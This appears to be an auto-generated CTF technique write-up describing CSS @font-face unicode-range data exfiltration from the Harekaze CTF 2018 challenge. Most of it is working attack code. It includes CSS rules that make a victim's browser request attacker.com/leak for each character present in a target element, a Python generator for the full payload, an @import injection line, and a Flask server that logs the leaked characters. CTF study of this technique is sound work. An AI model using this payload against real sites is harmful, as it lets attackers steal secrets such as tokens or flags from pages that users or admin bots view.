# CTF Web - Advanced Client-Side Attacks - CSS @font-face unicode-range Data Exfiltration (Harekaze CTF 2018)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AE1AEEEBF6AA81BE`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/client-side-advanced.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side-advanced.md#css-font-face-unicode-range-data-exfiltration-harekaze-ctf-2018
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

Define a custom @font-face per character with a unicode-range that matches exactly one code point. When a headless browser (or admin bot) renders an element containing the target text, the browser fetches a different font URL for each character actually present. The attacker's server logs reveal which characters exist in the target element.

## Concept

Apply the documented CSS @font-face unicode-range Data Exfiltration (Harekaze CTF 2018) technique when a challenge shows the same pattern.

## Objective

Apply the documented CSS @font-face unicode-range Data Exfiltration (Harekaze CTF 2018) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 2/2 snippets parsed; none executed.

## Indicators

- Define a custom @font-face per character with a unicode-range that matches exactly one code point. When a headless browser (or admin bot) renders an element containing the target t
- CSS @font-face unicode-range Data Exfiltration (Harekaze CTF 2018)

## Tools

python, file

## Phases

### analysis: Recognize CSS @font-face unicode-range Data Exfiltration (Harekaze CTF 2018)

Define a custom @font-face per character with a unicode-range that matches exactly one code point. When a headless browser (or admin bot) renders an element containing the target text, the browser fetches a different font URL for each character actually present. The attacker's server logs reveal which characters exist in the target element.

### exploitation: CSS @font-face unicode-range Data Exfiltration (Harekaze CTF 2018)

Apply the documented css @font-face unicode-range data exfiltration (harekaze ctf 2018) technique with challenge-specific parameters and inspect the result.

Documented artifact:
/* Each @font-face triggers a fetch only if that character exists in .target */
@font-face { font-family: exfil; src: url('http://attacker.com/leak?c=a'); unicode-range: U+0061; }
@font-face { font-family: exfil; src: url('http://attacker.com/leak?c=b'); unicode-range: U+0062; }
@font-face { font-family: exfil; src: url('http://attacker.com/leak?c=c'); unicode-range: U+0063; }
@font-face { font-family: exfil; src: url('http://attacker.com/leak?c=0'); unicode-range: U+0030; }
@font-face { font-family: exfil; src: url('http://attacker.com/leak?c=1'); unicode-range: U+0031; }
/* ... one per character in the target alphabet ... */
@font-face { font-family: exfil; src: url('http://attacker.com/leak?c=_'); unicode-range: U+005F; }
@font-face { font-family: exfil; src: url('http://attacker.com/leak?c=%7B'); unicode-range: U+007B; } /* { */
@font-face { font-family: exfil; src: url('http://attacker.com/leak?c=%7D'); unicode-range: U+007D; } /* } */

/* Apply the font to the element containing the secret */
.target { font-family: exfil; }

### analysis: CSS @font-face unicode-range Data Exfiltration (Harekaze CTF 2018) (implementation 2)

Apply the documented css @font-face unicode-range data exfiltration (harekaze ctf 2018) technique with challenge-specific parameters and inspect the result.

```python
# Generate the full @font-face CSS payload
import string

charset = string.ascii_lowercase + string.digits + "_{}"
css_rules = []
for c in charset:
    code_point = f"U+{ord(c):04X}"
    encoded_c = c if c.isalnum() else f"%{ord(c):02X}"
    css_rules.append(
        f"@font-face {{ font-family: exfil; "
        f"src: url('http://attacker.com/leak?c={encoded_c}'); "
        f"unicode-range: {code_point}; }}"
    )
css_rules.append(".target { font-family: exfil; }")
payload = "\n".join(css_rules)

# Host as CSS file — MUST serve with Content-Type: text/css for cross-origin
# Inject via: 
# Or via CSS injection: @import url('http://attacker.com/exfil.css');
```

### analysis: CSS @font-face unicode-range Data Exfiltration (Harekaze CTF 2018) (implementation 3)

Apply the documented css @font-face unicode-range data exfiltration (harekaze ctf 2018) technique with challenge-specific parameters and inspect the result.

```python
# Server-side: collect leaked characters
from flask import Flask, request

app = Flask(__name__)
leaked_chars = set()

@app.route('/leak')
def leak():
    c = request.args.get('c', '')
    leaked_chars.add(c)
    print(f"Leaked chars so far: {''.join(sorted(leaked_chars))}")
    # Return a minimal valid font file (or 404 — the request itself is the leak)
    return '', 204

app.run(host='0.0.0.0', port=80)
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/client-side-advanced.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side-advanced.md#css-font-face-unicode-range-data-exfiltration-harekaze-ctf-2018

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
